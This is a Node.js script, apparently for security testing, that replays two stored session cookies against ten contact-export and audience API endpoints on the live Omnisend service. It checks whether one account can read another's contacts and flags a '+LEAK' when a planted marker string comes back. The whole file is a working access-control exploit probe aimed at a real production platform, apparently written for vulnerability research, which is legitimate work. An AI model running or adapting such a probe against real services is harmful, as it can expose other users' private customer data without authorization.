const fs = require('fs');

const CT = '6b3583155be0453d44e2cb2b';
const V = '6b357f7fe0e24c98ccb52033';
const C1 = fs.readFileSync('cookie1.txt', 'utf8');
const C2 = fs.readFileSync('cookie2.txt', 'utf8');

const gets = [
  `/REST/contacts/v1/export?brandId=${V}`,
  `/REST/contacts/v2/export?brandId=${V}`,
  `/REST/contacts/v1/export`,
  `/REST/contacts/v1/contact/${CT}/export`,
  `/REST/contacts/v1/contacts/${CT}?brandId=${V}`,
  `/REST/contacts/v1/contacts/${CT}/details`,
  `/REST/contacts/v1/contacts?contactIds=${CT}&brandId=${V}`,
  `/REST/audience/v1/contacts/${CT}`,
  `/REST/audience/v2/contacts/${CT}`,
  `/REST/audience/v1/segments/contact-list?brandId=${V}`,
];

(async () => {
  for (const path of gets) {
    const out = [];
    for (const [who, ck] of [['A', C1], ['O', C2]]) {
      const r = await fetch('https://app.omnisend.com' + path, { headers: { cookie: ck, accept: 'application/json' } });
      const t = (await r.text()).replace(/\s+/g, ' ');
      out.push(`${who}:${r.status}${t.includes('victim-probe') ? '+LEAK' : ''}`);
    }
    console.log(`${out.join(' ')}  ${path.slice(0, 72)}`);
  }
})();
